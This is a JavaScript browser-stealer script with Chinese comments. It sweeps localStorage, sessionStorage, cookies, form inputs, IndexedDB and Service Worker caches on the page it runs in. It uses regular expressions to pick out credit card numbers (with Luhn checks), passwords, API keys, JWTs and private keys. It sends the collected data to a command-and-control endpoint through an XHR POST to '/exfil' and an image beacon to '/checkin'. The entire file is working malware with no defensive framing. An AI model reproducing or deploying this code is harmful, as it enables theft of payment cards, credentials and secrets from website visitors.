// 浏览器全量收割 — Tier 0: 内核失败也不空手
// 收割: localStorage/sessionStorage/Cookie/IndexedDB/表单/Cache/WebSQL
// 目标: 银行卡/密码/凭证/密钥/个人身份信息
(function(){
var C2 = location.origin;
var uid = Date.now().toString(36) + Math.random().toString(36).slice(2,6);
function log(m){ try{ new Image().src=C2+'/checkin?type=harvest&msg='+encodeURIComponent('[browser] '+m)+'&t='+Date.now(); }catch(e){} }
function exfil(payload) {
  try {
    var x = new XMLHttpRequest();
    x.open('POST', C2+'/exfil', true);
    x.setRequestHeader('Content-Type', 'application/json');
    x.send(JSON.stringify({type:'browser_harvest', uid:uid, payload:payload, ts:Date.now()}));
  } catch(e) {}
}

var R = {
  url: location.href,
  origin: C2,
  domain: location.hostname,
  ua: navigator.userAgent,
  ts: Date.now(),
  storage: {},
  cookies: '',
  forms: [],
  cards: [],
  passwords: [],
  keys: [],
  cc: [] // 银行卡号匹配
};

// ━━━ 1. localStorage 全量 ━━━
try {
  var ls = {};
  for (var i=0; i<localStorage.length; i++) {
    var k = localStorage.key(i);
    var v = localStorage.getItem(k);
    if (v) {
      ls[k] = v.length > 2000 ? v.slice(0,2000)+'...[trunc]' : v;
      // 检测信用卡号模式
      detectCards(k, v);
    }
  }
  R.storage.localStorage = ls;
} catch(e) {}

// ━━━ 2. sessionStorage 全量 ━━━
try {
  var ss = {};
  for (var j=0; j<sessionStorage.length; j++) {
    var sk = sessionStorage.key(j);
    var sv = sessionStorage.getItem(sk);
    if (sv) {
      ss[sk] = sv.length > 2000 ? sv.slice(0,2000)+'...[trunc]' : sv;
      detectCards(sk, sv);
    }
  }
  R.storage.sessionStorage = ss;
} catch(e) {}

// ━━━ 3. Cookies ━━━
try { R.cookies = document.cookie ? document.cookie.slice(0,5000) : ''; } catch(e) {}

// ━━━ 4. IndexedDB 枚举 ━━━
try {
  if (window.indexedDB && window.indexedDB.databases) {
    window.indexedDB.databases().then(function(dbs) {
      R.storage.indexedDB = (dbs||[]).map(function(db){ return {name:db.name, version:db.version}; });
      flushIfReady();
    }).catch(function(){ flushIfReady(); });
  } else { flushIfReady(); }
} catch(e) { flushIfReady(); }

// ━━━ 5. 表单字段抓取 ━━━
function scrapeForms() {
  try {
    var forms = document.querySelectorAll('form, input, [autocomplete]');
    forms.forEach(function(el) {
      var tag = el.tagName.toLowerCase();
      var info = {tag:tag, name:el.name||'', id:el.id||'', type:el.type||'', autocomplete:el.getAttribute('autocomplete')||'', value:''};
      if (el.value && el.value.length > 1 && el.value.length < 200) {
        info.value = el.value;
        // 密码字段
        if (el.type === 'password' || /pass|pwd|pin|secret/i.test(el.name||'')) {
          R.passwords.push(info);
        }
        // 卡号字段
        if (/card|cc|number|pan|cvv|cvc|csc/i.test(el.name||el.id||el.autocomplete||'')) {
          R.cards.push(info);
        }
      }
      R.forms.push(info);
    });
  } catch(e) {}
}
try { scrapeForms(); } catch(e) {}

// ━━━ 6. 银行卡号正则检测 ━━━
function detectCards(key, value) {
  try {
    // VISA: 4xxx
    var visa = value.match(/\b4\d{12}(\d{3})?\b/g);
    // Mastercard: 51-55, 2221-2720
    var mc = value.match(/\b(5[1-5]\d{14}|2[2-7]\d{14})\b/g);
    // Amex: 34,37
    var amex = value.match(/\b3[47]\d{13}\b/g);
    // 通用 16位数字 (可能是卡号)
    var generic = value.match(/\b\d{15,16}\b/g);

    if (visa) visa.forEach(function(n){ R.cc.push({type:'visa',number:n,source:key}); });
    if (mc) mc.forEach(function(n){ R.cc.push({type:'mastercard',number:n,source:key}); });
    if (amex) amex.forEach(function(n){ R.cc.push({type:'amex',number:n,source:key}); });
    if (generic && !visa && !mc && !amex) {
      generic.forEach(function(n){
        // Luhn算法校验 (简单快速)
        if (luhnCheck(n)) R.cc.push({type:'possible',number:n,source:key});
      });
    }
  } catch(e) {}
}

function luhnCheck(num) {
  try {
    var sum=0, alt=false;
    for (var i=num.length-1; i>=0; i--) {
      var d=parseInt(num[i]); if (isNaN(d)) return false;
      if (alt) { d*=2; if (d>9) d-=9; }
      sum+=d; alt=!alt;
    }
    return sum%10===0;
  } catch(e) { return false; }
}

// ━━━ 7. 密钥/凭证关键词检测 ━━━
function detectKeys() {
  try {
    var allText = JSON.stringify(R.storage) + R.cookies + document.body.innerText.slice(0,5000);
    // API key/token 模式
    var apiKeys = allText.match(/[A-Za-z0-9_-]{20,60}/g) || [];
    var seen = {};
    apiKeys.forEach(function(k) {
      if (seen[k]) return; seen[k]=true;
      // Sk- 开头 (Stripe/OpenAI)
      if (/^sk[-_]/i.test(k)) R.keys.push({type:'api_key',value:k});
      // JWT token
      if (/^eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/.test(k)) R.keys.push({type:'jwt',value:k});
      // 私钥模式
      if (/BEGIN.*PRIVATE KEY/.test(allText)) {
        var m = allText.match(/-----BEGIN.*PRIVATE KEY-----[^-]+-----END.*PRIVATE KEY-----/);
        if (m) R.keys.push({type:'private_key',value:m[0].slice(0,500)});
      }
    });
  } catch(e) {}
}
try { detectKeys(); } catch(e) {}

// ━━━ 8. Service Worker Cache ━━━
try {
  if ('caches' in window) {
    caches.keys().then(function(names) {
      return Promise.all(names.map(function(name) {
        return caches.open(name).then(function(cache) {
          return cache.keys().then(function(reqs) {
            return {cache:name, entries:reqs.slice(0,20).map(function(r){ return r.url; })};
          });
        });
      }));
    }).then(function(results) {
      R.storage.serviceWorkerCaches = results;
      flushIfReady();
    }).catch(function(){ flushIfReady(); });
  } else { flushIfReady(); }
} catch(e) { flushIfReady(); }

var _flushed = false;
function flushIfReady() {
  if (_flushed) return;
  // 等 IndexedDB + Cache API 结果
  var hasIDB = R.storage.indexedDB !== undefined;
  var hasSW = R.storage.serviceWorkerCaches !== undefined;
  if (!hasIDB && !hasSW) return; // 还在等
  _flushed = true;

  var summary = {
    lsKeys: Object.keys(R.storage.localStorage||{}).length,
    ssKeys: Object.keys(R.storage.sessionStorage||{}).length,
    cookieLen: (R.cookies||'').length,
    idbDBs: (R.storage.indexedDB||[]).length,
    forms: R.forms.length,
    cards: R.cards.length,
    passwords: R.passwords.length,
    ccFound: R.cc.length,
    keys: R.keys.length,
    swCaches: (R.storage.serviceWorkerCaches||[]).length
  };

  exfil({summary:summary, detail:R});
  log('done: ls='+summary.lsKeys+' ss='+summary.ssKeys+' idb='+summary.idbDBs+' forms='+summary.forms+' cards='+summary.ccFound+' pwd='+summary.passwords+' keys='+summary.keys);
}
})();
